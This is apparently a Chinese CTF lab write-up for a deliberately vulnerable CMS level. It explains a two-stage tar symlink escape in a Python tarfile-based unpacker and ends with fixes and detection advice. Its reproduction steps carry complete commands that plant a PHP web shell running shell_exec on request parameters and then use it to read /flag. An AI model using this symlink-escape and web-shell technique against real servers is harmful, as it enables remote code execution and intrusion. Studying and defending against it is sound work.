# 第 25 关 · Folio CMS 目录同步

## 1. 关卡信息

| 项 | 值 |
|---|---|
| 系统 | Folio CMS（WordPress 后台视觉语言） |
| 栈 | PHP 8.3.35 / Apache 2.4.69 + Python 3.13 tarfile |
| 容器 | `upload-labs-next/folio-25:1` |
| 端口 | `127.0.0.1:8125` → 容器 `80` |
| flag | `/flag`，由 `PALA_FLAG` / `LAB_FLAG` 注入 |
| 发布目录 | `/var/www/html/site`（Web 可读，PHP 不执行） |
| 媒体目录 | `/var/www/html/uploads`（PHP 可执行） |

## 2. 环境与启动

```bash
cd upload-labs-next/systems/folio-cms/levels/25-directory-sync
LAB_PORT=8125 docker compose -f docker/docker-compose.yaml up -d --build
curl -sS http://127.0.0.1:8125/healthz.php    # ok
```

镜像在 `php:8.3.35-apache` 上安装 `python3-minimal`；`sync.py` 负责解包。入口脚本创建 `/site`、`/uploads`、`/var` 并交给 `www-data`。Apache 配置把 `/site` 设为静态：

```apache
<Directory /var/www/html/site>
  SetHandler default-handler
  php_admin_flag engine off
  Require all granted
</Directory>
```

## 3. 业务链路

- `GET /index.php`：发布目录状态、同步包上传、同步记录。
- `POST /upload.php`：字段 `package`，接受 `.tar`，大小 ≤ 5 MB；解包到 `/site`。
- `GET /site/`：发布后的静态站点。
- `GET /healthz.php`：健康检查。

正常业务下，运营上传含 `index.html`、`assets/style.css` 的 tar，页面与样式出现在 `/site/`，同步记录显示条目数。

## 4. 相关源码

`src/upload.php:44-55` 调用 Python worker：

```php
$cmd = 'python3 /usr/local/bin/folio-sync.py ' . escapeshellarg($tar) . ' ' . escapeshellarg(SITE_DIR) . ' 2>&1';
$lines = [];
$code = 1;
exec($cmd, $lines, $code);
$result = json_decode(trim((string)(end($lines) ?: '')), true);
```

`sync.py:24-36` 只检查成员名，不检查成员类型：

```python
for m in members:
    name = m.name
    if name.startswith("/") or ".." in name.split("/"):
        fail("path")
    total += m.size
    ...
tf.extractall(dest, filter="fully_trusted")
```

`docker/Dockerfile:8-15` 把 `/site` 配置为静态目录；`/uploads` 仍是普通 PHP 目录。

## 5. 根因

一句话：**解包器只校验 tar 成员名，不拒绝符号链接成员；第二段包里的 `shared/uploads/shell.php` 沿第一段创建的 `shared -> /var/www/html` 链接写出发布目录，落进可执行的 `/uploads`。**

三个条件：

1. `sync.py` 的校验只针对 `name` 中的 `..` 和绝对路径，没有检查 `m.issym()` / `m.islnk()`，也没有检查链接目标；
2. `tarfile.extractall(..., filter="fully_trusted")` 保留符号链接，并在后续成员写入时跟随链接；
3. `/site` 禁止 PHP 执行，但链接指向的 `/var/www/html/uploads` 允许执行。

第一段包只创建 `shared -> /var/www/html`，单独不会产生目标文件；第二段包才通过 `shared/uploads/shell.php` 写入。

## 6. 复现步骤

### 6.1 正常同步

```bash
mkdir -p /tmp/folio25/normal/assets
cat > /tmp/folio25/normal/index.html <<'HTML'
<!doctype html><meta charset="utf-8"><title>秋季活动</title>
<h1>秋季活动</h1><p>新品预览与门店活动。</p>
HTML
printf 'body{background:#f6f7f7}\n' > /tmp/folio25/normal/assets/style.css
tar -cf /tmp/folio25/autumn.tar -C /tmp/folio25/normal index.html assets

curl -sS -o /dev/null -w '%{redirect_url}\n' \
  -F 'package=@/tmp/folio25/autumn.tar;filename=autumn.tar' \
  http://127.0.0.1:8125/upload.php
# .../index.php?synced=autumn.tar

curl -sS http://127.0.0.1:8125/site/index.html
# <h1>秋季活动</h1>
```

### 6.2 反例：直接写入发布目录不执行

```bash
mkdir -p /tmp/folio25/direct
printf '<?php echo "direct"; ?>\n' > /tmp/folio25/direct/direct.php
tar -cf /tmp/folio25/direct.tar -C /tmp/folio25/direct direct.php
curl -sS -o /dev/null -F 'package=@/tmp/folio25/direct.tar;filename=direct.tar' \
  http://127.0.0.1:8125/upload.php

curl -sS http://127.0.0.1:8125/site/direct.php
# 返回源码，不执行；不包含 flag
```

带 `../` 的成员被拒绝：

```bash
python3 - <<'PY'
import tarfile, io
t = tarfile.open('/tmp/folio25/bad.tar', 'w')
info = tarfile.TarInfo('../evil.php')
data = b'<?php echo "bad"; ?>'
info.size = len(data)
t.addfile(info, io.BytesIO(data))
t.close()
PY
curl -sS -o /dev/null -w '%{redirect_url}\n' \
  -F 'package=@/tmp/folio25/bad.tar;filename=bad.tar' \
  http://127.0.0.1:8125/upload.php
# ...error=path
```

### 6.3 第一段：创建链接

```bash
mkdir -p /tmp/folio25/stage1
ln -s /var/www/html /tmp/folio25/stage1/shared
tar -cf /tmp/folio25/stage1.tar -C /tmp/folio25/stage1 shared

curl -sS -o /dev/null -w '%{redirect_url}\n' \
  -F 'package=@/tmp/folio25/stage1.tar;filename=stage1.tar' \
  http://127.0.0.1:8125/upload.php
# ...synced=stage1.tar

curl -sS -o /dev/null -w '%{http_code}\n' \
  http://127.0.0.1:8125/uploads/shell.php
# 404：此时还没有写入目标文件
```

### 6.4 第二段：借链接写入

```bash
mkdir -p /tmp/folio25/stage2/shared/uploads
printf '<?php echo shell_exec($_GET[0] ?? "id"); ?>\n' \
  > /tmp/folio25/stage2/shared/uploads/shell.php
tar -cf /tmp/folio25/stage2.tar -C /tmp/folio25/stage2 shared

curl -sS -o /dev/null -w '%{redirect_url}\n' \
  -F 'package=@/tmp/folio25/stage2.tar;filename=stage2.tar' \
  http://127.0.0.1:8125/upload.php
# ...synced=stage2.tar

curl -sS 'http://127.0.0.1:8125/uploads/shell.php?0=cat%20/flag'
# <注入的 flag>
```

## 7. flag 获取与验证

实际输出：

```text
$ curl -sS 'http://127.0.0.1:8125/uploads/shell.php?0=cat%20/flag'
<注入的 flag>
```

## 8. 修复建议

1. **拒绝链接成员**：解包前检查 `m.issym()`、`m.islnk()`、`m.isdev()`，只允许普通文件和目录；需要保留链接时，校验目标必须位于解包根内。
2. **使用安全过滤器**：Python 3.12+ 用 `filter="data"`（会剥离链接与设备文件）或 `tarfile.data_filter`；不要用 `fully_trusted` 处理用户上传。
3. **realpath 包含性检查**：每个成员写入前对 `os.path.realpath(os.path.join(dest, name))` 做前缀校验，防止链接与 `..` 组合逃逸。
4. **临时目录 + 复制**：先解包到隔离临时目录，只把普通文件复制到发布目录，复制时重新生成路径与扩展名。
5. **发布目录禁执行**：`/site` 已禁 PHP；进一步把发布目录放到 Web 根之外，由只读静态服务提供，媒体目录与发布目录分离。
6. **最小权限**：解包 worker 使用独立低权限用户，工作目录不包含 Web 根；限制解包条目数、总大小与 CPU/内存。

## 9. 与真实来源的差异声明

| 项 | 本实现 | 真实来源 |
|---|---|---|
| 机制 | tar symlink 两段式：先建链到 Web 根，再穿链写脚本 | 长城杯 2025 `EZ_upload`（报告 [42]） |
| 栈 | PHP 页面 + Python 3.13 `tarfile` worker | 原题实现未逐行核对 |
| 业务 | Folio CMS 目录同步（虚构） | 赛题业务不同 |
| 第一段链接目标 | `/var/www/html` | 原题 `my_link -> /var/www/html` |
| 第二段落点 | `/var/www/html/uploads/shell.php` | 原题 `my_link/myshell.php` |
| 是否原题复现 | **否**，按公开 writeup 的两段式语义重建 | 不声称使用原题源码或镜像 |

## 10. 检测与防御视角

- 解包日志中记录成员类型；出现 `symlink`/`hardlink` 即告警。
- 监控发布目录与媒体目录之间新增的软链接，尤其是绝对路径目标。
- 上传包内同时出现链接条目和“链接名下写文件”的条目，是典型两段式特征。
- 发布目录禁止脚本执行；媒体目录与发布目录使用不同挂载与不同权限。
- 对解包后的文件做 inode/路径审计，确认没有文件落在目标根之外。
